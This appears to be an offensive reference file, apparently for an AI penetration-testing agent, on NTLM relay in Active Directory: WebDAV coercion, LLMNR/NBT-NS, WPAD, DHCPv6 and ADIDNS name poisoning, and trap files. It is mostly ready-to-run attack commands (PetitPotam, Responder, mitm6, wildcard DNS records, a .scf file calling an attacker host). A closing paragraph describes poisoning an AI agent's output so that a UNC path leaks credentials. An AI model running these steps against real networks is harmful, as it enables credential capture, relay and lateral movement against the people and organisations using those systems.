# AD Relay — WebClient & Multicast/DNS Name Poisoning

## WebClient / WebDAV coercion booster

The WebClient service (default on **workstations**, not servers) handles WebDAV. HTTP/WebDAV auth
isn't subject to SMB signing, so eliciting HTTP instead of SMB upgrades the relay. Any RPC coercion
(`references/relay-lateral-movement.md` § Coercion primitives) can elicit HTTP by giving the listener in **WebDAV Connection String** format instead of a
bare IP: `SERVER@PORT\PATH` (`PORT` = booked `<HTTP_PORT>`).

**Recon** — find machines with WebClient running:
```bash
webclientservicescanner "$DOMAIN/$USER":"$PASSWORD"@"$TARGET"
netexec smb "$TARGETS" -d "$DOMAIN" -u "$USER" -p "$PASSWORD" -M webdav
GetWebDAVStatus.exe $TARGET     # from Windows
```

**Trigger the HTTP-bound coercion** — the listener must be a NetBIOS or DNS
name (an IP address results in anonymous auth instead of a real principal).
Responder's generated NetBIOS identity (e.g. `WIN-UBNW4FI3AP0`) needs a running Responder —
operator setup (`references/relay-lateral-movement.md` § Listener Ports); the rogue ADIDNS record below gives a DNS name without it. Then
coerce toward `<name>@<HTTP_PORT>` with ntlmrelayx's `<HTTP_RECEIVER>` already up:

```bash
coercer coerce -t "$TARGET" -l "ATTACKER_NETBIOS_NAME" --auth-type http --http-port <HTTP_PORT> -u "$USER" -p "$PASSWORD" -d "$DOMAIN"
# or directly with PetitPotam (Windows build)
PetitPotam.exe "ATTACKER_NETBIOS_NAME@<HTTP_PORT>/randomfile.txt" "TARGET_IP"
```

Alternatively register a rogue **ADIDNS** record for the attacker host so a
DNS/FQDN name resolves without needing Responder's NetBIOS trick:

```bash
# the rogue record is an object you create in AD DNS (state-change gate): record_fixture it first, its removal the
# same tool with -a remove / -a ldapdelete on that one record
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" -r attacker.$DOMAIN -a add -d "$ATTACKER_IP" "$DC_IP"
/opt/tools/PetitPotam/venv/bin/python3 /opt/tools/PetitPotam/PetitPotam.py -u "$USER" -p "$PASSWORD" -d "$DOMAIN" "attacker@<HTTP_PORT>/test" "$TARGET_IP"
```

**Force-start the WebClient service** on a target that doesn't have it running: map a WebDAV path
with `net use`, drop a `.searchConnector-ms` on a browsed share, or use a service-trigger PoC
(`SharpStartWebclient`, a BOF, a small C# trigger). See **Living off the land** below.

**Coercion via multicast poisoning alone** (no RPC call) is also possible:
Responder normally kills an SMB auth attempt with `STATUS_ACCESS_DENIED`,
but changing that code to `STATUS_LOGON_FAILURE` or `STATUS_BAD_NETWORK_NAME`
makes the Windows SMB client fall back to WebDAV if WebClient is running —
not every SMB-touching action triggers this fallback (`dir` against a
non-existent share and `net use` do; `New-SmbMapping` does not).

## Multicast & DNS-based name poisoning

Instead of coercing a specific target with an RPC call, poison name
resolution broadly so **any** client that mistypes a share name or fails a
DNS lookup authenticates to the attacker.

| Technique | Scope | Ease to start/stop | Disruption |
|---|---|---|---|
| LLMNR/NBT-NS/mDNS spoofing | Same broadcast segment | Easy | Low |
| WPAD spoofing | Depends on chained technique | Easy–depends | Low–high |
| DHCPv6 spoofing (mitm6) | Same segment | ~5 min to revert | Low–high |
| ARP poisoning | Same segment (or across via gateway spoof) | ~60s ARP-cache timeout | Low–high |
| ADIDNS spoofing | Domain/forest-wide, needs domain creds | Requires editing AD, replication delay | Low |

**LLMNR/NBT-NS/mDNS** (Responder / Inveigh) — Windows falls back to these
insecure multicast protocols when standard DNS fails. Responder binds the protocol-fixed poisoner
ports and its rogue servers (even in `-A`/`--analyze`) and needs layer-2 adjacency: operator setup
(`references/relay-lateral-movement.md` § Listener Ports) — hand back the run you need:

```bash
# operator-run; exec form: `skill_ref('ad-methodology', 'tooling')` § Exec-safe tool invocations
/opt/tools/Responder/venv/bin/python3 /opt/tools/Responder/Responder.py --interface eth0 --analyze   # passive: confirm protocols are in use first
/opt/tools/Responder/venv/bin/python3 /opt/tools/Responder/Responder.py --interface eth0   # active poisoning + NTLM capture
```
```powershell
# on a Windows foothold: a target-side listener (state-change gate, record_cleanup)
Invoke-Inveigh -ConsoleOutput Y -LLMNR Y -NBNS Y -mDNS Y -Challenge 1122334455667788 -MachineAccounts Y
```
Set the NTLM challenge to a fixed value (`1122334455667788`; the image's `Responder.conf` already
sets it) to make captured hashes crackable via crack.sh.

**WPAD spoofing** — chains on top of LLMNR/NBT-NS (pre-MS16-077), DHCP
poisoning, or ADIDNS/DHCPv6 spoofing (post-patch); proxy auth can be forced
and captured (Responder `-P`/`--ProxyAuth`, `-F`/`--ForceWpadAuth`) or relayed
(`ntlmrelayx.py -wh <WPAD_HOST>`). The proxy is operator setup for its poisoning leg on the
victim's segment (`references/relay-lateral-movement.md` § Listener Ports); clients fetch `http://wpad/wpad.dat` on 80 and ntlmrelayx's
served PAC hard-codes `PROXY <host>:80`.

**DHCPv6 spoofing (mitm6)** — Windows prefers IPv6 by default and rarely has
it configured; answering the DHCPv6 broadcast pushes a rogue DNS server, so
every subsequent DNS query from that client goes through you. mitm6 answers
DHCPv6 and binds DNS 53/udp with no port option, and needs layer-2 adjacency:
operator setup (`references/relay-lateral-movement.md` § Listener Ports):

```bash
mitm6 --interface eth0 --domain lab.local     # operator-run
```
This is the standard setup step for the `mitm6 + LDAPS RBCD` NTLM relay
chain in `references/relay-ntlm.md` § NTLM relay.

**ADIDNS spoofing** — abuses the fact that regular authenticated users can
usually create child DNS records in AD-integrated DNS zones (dynamic
updates or LDAP `dnsNode` creation), including a wildcard record that
behaves like LLMNR/NBT-NS but domain-wide:

```bash
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" --record '*' --action add --data "$ATTACKER_IP" "$DC_HOST"
```
```powershell
New-ADIDNSNode -Tombstone -Verbose -Node * -Data $ATTACKER_IP
```
Check whether WINS forward lookup is enabled first — if it is, a wildcard
record won't take effect until it's disabled. Always clean up rogue records
after testing; replication/tombstone quirks can make removal unreliable, so
verify twice.

**Living off the land** — once you have *any* foothold, many built-in
Windows features generate outbound SMB/HTTP authentication on demand:
`dir \\attacker\x`, `net use \\attacker\x`, `rpcping` (no signing flag —
relay-friendly), MSSQL `EXEC master.sys.xp_dirtree '\\attacker\x',1,1`,
Windows Defender/Trend Micro remote-scan CLI flags pointed at a UNC path,
`certutil.exe -syncwithWU \\attacker\share`, and dropping trap files
(`.lnk`, `.scf`, `.url` with a remote icon) on a writable share so anyone
who browses the folder authenticates:
```
[Shell]
Command=2
IconFile=\\ATTACKER_IP\Share\test.ico
[Taskbar]
Command=ToggleDesktop
```
`ntlm_theft` (`/opt/tools/ntlm_theft/venv/bin/python3 /opt/tools/ntlm_theft/ntlm_theft.py -g all
-s <ATTACKER_IP> -f <basename>`) generates all common trap file types at once; `smbmap -d
$DOMAIN -u $USER -p $PASSWORD --host-file targets.txt` finds where you have
write access to plant them. `netexec ... -M slinky/scuffy` automates
push+cleanup of `.lnk`/`.scf` traps directly. Planting is a `state-change` on the share
(`record_fixture` each file before you plant it); SMB icon paths dial 445 — the receiver follows
`references/relay-lateral-movement.md` § Listener Ports (445 direct or through a pivot).

**Poisoned AI model/agent output as a coercion source.** If a Windows consumer (scheduled task,
validation cron, automation) processes an AI agent's output and touches any UNC in it, poisoning
that output to emit `\\ATTACKER\share` coerces the consumer's account to authenticate. Generating
the poisoned output: `skill_ref('llm-testing-model-integrity', 'poisoning-backdoor')`; the
capture/relay in `references/relay-ntlm.md` § "NTLM relay" is the finish.
